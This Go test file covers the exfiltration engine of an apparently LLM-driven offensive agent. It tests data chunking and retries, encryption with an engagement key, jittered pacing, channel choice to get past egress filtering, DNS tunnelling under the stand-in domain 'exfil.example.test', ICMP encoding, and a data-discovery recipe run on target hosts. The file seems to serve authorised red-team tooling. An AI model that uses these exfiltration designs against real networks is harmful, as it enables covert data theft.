package server

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"forge/agent/behavior"
	"forge/agent/recipes"
	"forge/agent/rules"
)

// exfilRecorder is a transport fake: it records delivered packets and can drop
// a chunk index a bounded number of times before delivering it.
type exfilRecorder struct {
	packets  []ExfilPacket
	attempts map[int]int
	failures map[int]int
}

func (r *exfilRecorder) Send(_ context.Context, p ExfilPacket) error {
	if r.attempts == nil {
		r.attempts = map[int]int{}
	}
	r.attempts[p.ChunkIndex]++
	if r.failures[p.ChunkIndex] > 0 {
		r.failures[p.ChunkIndex]--
		return errors.New("simulated drop")
	}
	r.packets = append(r.packets, p)
	return nil
}

type exfilClock struct {
	now    time.Time
	delays []time.Duration
}

func (c *exfilClock) sleep(_ context.Context, d time.Duration) error {
	c.delays = append(c.delays, d)
	c.now = c.now.Add(d)
	return nil
}

func testExfilKey(t *testing.T) (*ExfilKey, []byte) {
	t.Helper()
	raw := bytes.Repeat([]byte{0x5a}, exfilKeySize)
	key, err := newExfilKey(raw)
	if err != nil {
		t.Fatalf("newExfilKey: %v", err)
	}
	return key, raw
}

func testExfilEngine(t *testing.T, transport ExfilTransport, dir string) *ExfilEngine {
	t.Helper()
	key, _ := testExfilKey(t)
	clock := &exfilClock{now: time.Date(2026, 10, 30, 12, 0, 0, 0, time.Local)}
	jitter := behavior.New(behavior.Options{
		Config: behavior.DefaultConfig(), Seed: 11,
		Now:   func() time.Time { return clock.now },
		Sleep: clock.sleep,
	})
	return &ExfilEngine{
		Key:         key,
		Channel:     ExfilChannelHTTPS,
		Transport:   transport,
		EvidenceDir: dir,
		ChunkSize:   64,
		MaxRetries:  2,
		Pacer:       NewExfilPacer(10*time.Millisecond, jitter, clock.sleep),
	}
}

func TestExfilChunkSplitAndReassemblyOutOfOrder(t *testing.T) {
	data := []byte("abcdefghijklmnopqrstuvwxyz0123456789")
	chunks, err := SplitExfilChunks(data, 7)
	if err != nil {
		t.Fatalf("SplitExfilChunks: %v", err)
	}
	if len(chunks) != 6 {
		t.Fatalf("chunks = %d, want 6", len(chunks))
	}
	receiver, err := NewExfilReassembler(len(chunks))
	if err != nil {
		t.Fatalf("NewExfilReassembler: %v", err)
	}
	// Deliver out of order, then replay one chunk as a retry.
	for _, i := range []int{3, 0, 5, 1, 4, 2, 3} {
		if err := receiver.Add(chunks[i]); err != nil {
			t.Fatalf("Add(%d): %v", i, err)
		}
	}
	got, err := receiver.Assemble()
	if err != nil {
		t.Fatalf("Assemble: %v", err)
	}
	if !bytes.Equal(got, data) {
		t.Fatalf("reassembled %q, want %q", got, data)
	}
}

func TestExfilChunkDroppedChunkRetry(t *testing.T) {
	chunks, err := SplitExfilChunks([]byte("0123456789abcdef"), 4)
	if err != nil {
		t.Fatalf("SplitExfilChunks: %v", err)
	}
	receiver, _ := NewExfilReassembler(len(chunks))
	for _, i := range []int{0, 3} {
		if err := receiver.Add(chunks[i]); err != nil {
			t.Fatalf("Add(%d): %v", i, err)
		}
	}
	if missing := receiver.Missing(); len(missing) != 2 || missing[0] != 1 || missing[1] != 2 {
		t.Fatalf("missing = %v, want [1 2]", missing)
	}
	if batch := receiver.NextRetry(1); len(batch) != 1 || batch[0] != 1 {
		t.Fatalf("NextRetry(1) = %v, want [1]", batch)
	}
	for _, idx := range receiver.Missing() {
		if err := receiver.Add(chunks[idx]); err != nil {
			t.Fatalf("retry Add(%d): %v", idx, err)
		}
	}
	got, err := receiver.Assemble()
	if err != nil {
		t.Fatalf("Assemble after retry: %v", err)
	}
	if string(got) != "0123456789abcdef" {
		t.Fatalf("reassembled %q", got)
	}
}

func TestExfilEngineRetriesDroppedChunk(t *testing.T) {
	dir := t.TempDir()
	recorder := &exfilRecorder{failures: map[int]int{1: 1}}
	engine := testExfilEngine(t, recorder, dir)
	plaintext := bytes.Repeat([]byte("sensitive-but-never-returned"), 9)
	result, err := engine.Transfer(context.Background(), "artefact-1", plaintext)
	if err != nil {
		t.Fatalf("Transfer: %v", err)
	}
	if result.Retries != 1 {
		t.Fatalf("retries = %d, want 1", result.Retries)
	}
	if len(recorder.packets) != result.Chunks {
		t.Fatalf("delivered %d packets, want %d", len(recorder.packets), result.Chunks)
	}
	receiver, _ := NewExfilReassembler(result.Chunks)
	for _, pkt := range recorder.packets {
		if err := receiver.Add(ExfilChunk{Index: pkt.ChunkIndex, Total: pkt.ChunkTotal, Data: pkt.Data}); err != nil {
			t.Fatalf("receiver.Add: %v", err)
		}
	}
	sealed, err := receiver.Assemble()
	if err != nil {
		t.Fatalf("Assemble: %v", err)
	}
	opened, err := engine.Key.Open(sealed)
	if err != nil {
		t.Fatalf("Open: %v", err)
	}
	if !bytes.Equal(opened, plaintext) {
		t.Fatal("round trip did not recover the artefact")
	}
}

func TestExfilEngineRateLimitTimingWithInjectedClock(t *testing.T) {
	dir := t.TempDir()
	clock := &exfilClock{now: time.Date(2026, 10, 30, 12, 0, 0, 0, time.Local)}
	jitter := behavior.New(behavior.Options{
		Config: behavior.DefaultConfig(), Seed: 5,
		Now:   func() time.Time { return clock.now },
		Sleep: clock.sleep,
	})
	key, _ := testExfilKey(t)
	const interval = 100 * time.Millisecond
	engine := &ExfilEngine{
		Key: key, Channel: ExfilChannelHTTPS, Transport: &exfilRecorder{},
		EvidenceDir: dir, ChunkSize: 32, MaxRetries: 1,
		Pacer: NewExfilPacer(interval, jitter, clock.sleep),
	}
	start := clock.now
	result, err := engine.Transfer(context.Background(), "rate", bytes.Repeat([]byte("r"), 200))
	if err != nil {
		t.Fatalf("Transfer: %v", err)
	}
	if len(clock.delays) != result.Chunks {
		t.Fatalf("paced %d sends, want %d", len(clock.delays), result.Chunks)
	}
	for i, d := range clock.delays {
		if d < interval {
			t.Fatalf("delay %d = %s, below the %s rate limit", i, d, interval)
		}
		if d > interval+behavior.DefaultDwellMax {
			t.Fatalf("delay %d = %s, above the jitter bound", i, d)
		}
	}
	if elapsed := clock.now.Sub(start); elapsed < time.Duration(result.Chunks)*interval {
		t.Fatalf("elapsed = %s, want at least %s", elapsed, time.Duration(result.Chunks)*interval)
	}
}

func TestExfilKeyNeverAppearsInLogsOrResults(t *testing.T) {
	dir := t.TempDir()
	key, raw := testExfilKey(t)
	rawHex := hex.EncodeToString(raw)
	recorder := &exfilRecorder{}
	engine := &ExfilEngine{
		Key: key, Channel: ExfilChannelHTTPS, Transport: recorder,
		EvidenceDir: dir, ChunkSize: 32, MaxRetries: 1,
		Pacer: NewExfilPacer(0, nil, func(context.Context, time.Duration) error { return nil }),
	}

	var logs bytes.Buffer
	previous := log.Writer()
	log.SetOutput(&logs)
	result, err := engine.Transfer(context.Background(), "secret-artefact", []byte("top-secret-material"))
	log.SetOutput(previous)
	if err != nil {
		t.Fatalf("Transfer: %v", err)
	}

	rendered := []string{
		fmt.Sprintf("%v", key),
		fmt.Sprintf("%+v", key),
		fmt.Sprintf("%#v", key),
		fmt.Sprintf("%s", key),
		fmt.Sprintf("%q", key),
		fmt.Sprintf("%x", key),
		fmt.Sprintf("%X", key),
		fmt.Sprintf("%v", *key),
		fmt.Sprintf("%+v", *key),
		fmt.Sprintf("%#v", *key),
		fmt.Sprintf("%+v", engine),
		key.ID(),
	}
	meta, _ := json.Marshal(result)
	rendered = append(rendered, string(meta), logs.String())
	for _, s := range rendered {
		if strings.Contains(s, rawHex) {
			t.Fatalf("raw key material leaked in %q", s)
		}
	}
	if result.KeyID != key.ID() || result.KeyID == "" {
		t.Fatalf("result key id = %q, want the derived id %q", result.KeyID, key.ID())
	}
	if strings.Contains(logs.String(), rawHex) {
		t.Fatal("raw key material appeared in the log")
	}
}

func TestExfilEvidenceLandingWritesHashes(t *testing.T) {
	dir := t.TempDir()
	key, raw := testExfilKey(t)
	clock := &exfilClock{now: time.Date(2026, 10, 30, 12, 0, 0, 0, time.Local)}
	engine := &ExfilEngine{
		Key: key, Channel: ExfilChannelHTTPS, Transport: &exfilRecorder{},
		EvidenceDir: dir, ChunkSize: 48, MaxRetries: 1,
		Pacer: NewExfilPacer(0, nil, clock.sleep),
	}
	plaintext := []byte("evidence-only landing payload")
	result, err := engine.Transfer(context.Background(), "artefact-evidence", plaintext)
	if err != nil {
		t.Fatalf("Transfer: %v", err)
	}

	blobPath := filepath.Join(dir, "exfil", "blobs", result.SHA256[:2], result.SHA256+".bin")
	blob, err := os.ReadFile(blobPath)
	if err != nil {
		t.Fatalf("read landed blob: %v", err)
	}
	sum := sha256.Sum256(blob)
	if got := hex.EncodeToString(sum[:]); got != result.SHA256 {
		t.Fatalf("landed hash = %s, want %s", got, result.SHA256)
	}
	opened, err := key.Open(blob)
	if err != nil {
		t.Fatalf("landed blob is not sealed with the engagement key: %v", err)
	}
	if !bytes.Equal(opened, plaintext) {
		t.Fatal("landed blob did not decrypt to the artefact")
	}

	index, err := os.ReadFile(filepath.Join(dir, "exfil", "index.jsonl"))
	if err != nil {
		t.Fatalf("read index: %v", err)
	}
	if bytes.Contains(index, []byte(hex.EncodeToString(raw))) {
		t.Fatal("raw key material written to the exfil index")
	}
	var record ExfilResult
	if err := json.Unmarshal(bytes.TrimSpace(index), &record); err != nil {
		t.Fatalf("index is not JSON: %v", err)
	}
	if record.SHA256 != result.SHA256 || record.KeyID != key.ID() || record.Channel != ExfilChannelHTTPS {
		t.Fatalf("index record = %+v", record)
	}
}

func TestExfilChannelSelectionMatrixFromEgressFacts(t *testing.T) {
	cases := []struct {
		name    string
		facts   ExfilFacts
		want    string
		wantErr bool
	}{
		{"open prefers https", ExfilFacts{Egress: EgressOpen}, ExfilChannelHTTPS, false},
		{"open with cloud staging", ExfilFacts{Egress: EgressOpen, CloudStaging: true}, ExfilChannelCloud, false},
		{"filtered with internal prefers chunked", ExfilFacts{Egress: EgressFiltered, InternalReachable: true}, ExfilChannelChunked, false},
		{"filtered without internal prefers dns", ExfilFacts{Egress: EgressFiltered}, ExfilChannelDNS, false},
		{"filtered forcing icmp", ExfilFacts{Egress: EgressFiltered, Allowed: []string{ExfilChannelICMP}}, ExfilChannelICMP, false},
		{"open forcing icmp", ExfilFacts{Egress: EgressOpen, Allowed: []string{ExfilChannelICMP}}, ExfilChannelICMP, false},
		{"unknown egress is refused", ExfilFacts{Egress: EgressUnknown}, "", true},
		{"unknown channel is refused", ExfilFacts{Egress: EgressOpen, Allowed: []string{"smtp"}}, "", true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, err := SelectExfilChannel(tc.facts)
			if tc.wantErr {
				if err == nil {
					t.Fatalf("SelectExfilChannel(%+v) = %q, want error", tc.facts, got.Channel)
				}
				return
			}
			if err != nil {
				t.Fatalf("SelectExfilChannel(%+v): %v", tc.facts, err)
			}
			if got.Channel != tc.want {
				t.Fatalf("channel = %q, want %q", got.Channel, tc.want)
			}
		})
	}
}

func TestExfilDNSEncoderDeterministicAndBounded(t *testing.T) {
	payload := bytes.Repeat([]byte{0x42}, 120)
	first, err := EncodeExfilDNS(payload, "exfil.example.test")
	if err != nil {
		t.Fatalf("EncodeExfilDNS: %v", err)
	}
	second, err := EncodeExfilDNS(payload, "exfil.example.test")
	if err != nil {
		t.Fatalf("EncodeExfilDNS second: %v", err)
	}
	if strings.Join(first, ",") != strings.Join(second, ",") {
		t.Fatal("DNS encoding is not deterministic")
	}
	if len(first) == 0 || len(first) > exfilDNSMaxRecords {
		t.Fatalf("query count = %d, want 1..%d", len(first), exfilDNSMaxRecords)
	}
	for _, name := range first {
		if len(name) > exfilDNSMaxNameLen {
			t.Fatalf("query name %q exceeds %d bytes", name, exfilDNSMaxNameLen)
		}
		if !strings.HasSuffix(name, ".exfil.example.test") {
			t.Fatalf("query name %q is not under the configured domain", name)
		}
		for _, label := range strings.Split(strings.TrimSuffix(name, ".exfil.example.test"), ".") {
			if len(label) > 63 {
				t.Fatalf("label %q exceeds 63 bytes", label)
			}
		}
	}
	if _, err := EncodeExfilDNS(bytes.Repeat([]byte{0x42}, 4000), "exfil.example.test"); err == nil {
		t.Fatal("oversized DNS payload must be refused")
	}
	if _, err := EncodeExfilDNS(payload, "bad domain"); err == nil {
		t.Fatal("invalid domain must be refused")
	}
}

func TestExfilICMPEncoderDeterministicAndBounded(t *testing.T) {
	payload := bytes.Repeat([]byte{0x17}, 200)
	first, err := EncodeExfilICMP(payload, 7)
	if err != nil {
		t.Fatalf("EncodeExfilICMP: %v", err)
	}
	second, err := EncodeExfilICMP(payload, 7)
	if err != nil {
		t.Fatalf("EncodeExfilICMP second: %v", err)
	}
	if !bytes.Equal(first, second) {
		t.Fatal("ICMP encoding is not deterministic")
	}
	if len(first) != len(exfilICMPMagic)+2+len(payload) {
		t.Fatalf("encoded length = %d", len(first))
	}
	if !bytes.HasPrefix(first, []byte(exfilICMPMagic)) {
		t.Fatal("encoded payload lost the magic prefix")
	}
	if _, err := EncodeExfilICMP(bytes.Repeat([]byte{0x17}, exfilICMPMaxData+1), 1); err == nil {
		t.Fatal("oversized ICMP payload must be refused")
	}
}

func TestExfilPlanRuleMatchesWithoutLLM(t *testing.T) {
	dir := rulesDir()
	if dir == "" {
		t.Fatal("rules directory not found")
	}
	set, err := rules.LoadDir(dir)
	if err != nil {
		t.Fatalf("load rules: %v", err)
	}
	rule, _, ok := set.MatchBest(rules.State{GoalType: "generic", PriorState: []string{"has_findings"}})
	if !ok || rule.ID != "exfil-plan" {
		t.Fatalf("matched rule = %+v (ok=%v), want exfil-plan", rule, ok)
	}
	if rule.Action.Kind() != "goal" {
		t.Fatalf("action = %+v, want a goal (no tool, no skill, no LLM call)", rule.Action)
	}
	if strings.TrimSpace(rule.Action.Goal) == "" {
		t.Fatal("exfil-plan goal text is empty")
	}
}

func TestDataDiscoveryRecipeBoundedAndDeterministic(t *testing.T) {
	set, err := recipes.LoadDir(filepath.Join("..", "skills", "exfil-recipes", "recipes"))
	if err != nil {
		t.Fatalf("load exfil recipes: %v", err)
	}
	var discovery recipes.Recipe
	for _, r := range set.Recipes() {
		if r.ID == "exfil-data-discovery" {
			discovery = r
		}
	}
	if discovery.ID == "" {
		t.Fatal("exfil-data-discovery recipe not found")
	}
	if len(discovery.Steps) < 2 {
		t.Fatalf("discovery steps = %d, want at least 2", len(discovery.Steps))
	}
	for i, step := range discovery.Steps {
		if step.NeedsLLM == nil {
			t.Fatalf("step %d must set needs_llm explicitly", i+1)
		}
		if step.TimeoutSeconds < recipes.MinTimeoutSeconds || step.TimeoutSeconds > recipes.MaxTimeoutSeconds {
			t.Fatalf("step %d timeout %d out of bounds", i+1, step.TimeoutSeconds)
		}
		if step.NeedsLLM != nil && *step.NeedsLLM {
			continue
		}
		if strings.ToLower(strings.TrimSpace(step.Tool)) != "bash" {
			t.Fatalf("step %d tool = %q, want bash", i+1, step.Tool)
		}
		if step.Transport != recipes.TransportTarget {
			t.Fatalf("step %d transport = %q, want target", i+1, step.Transport)
		}
	}
	last := discovery.Steps[len(discovery.Steps)-1]
	if last.NeedsLLM == nil || !*last.NeedsLLM {
		t.Fatal("the last discovery step must hand transfer to the planner")
	}
}
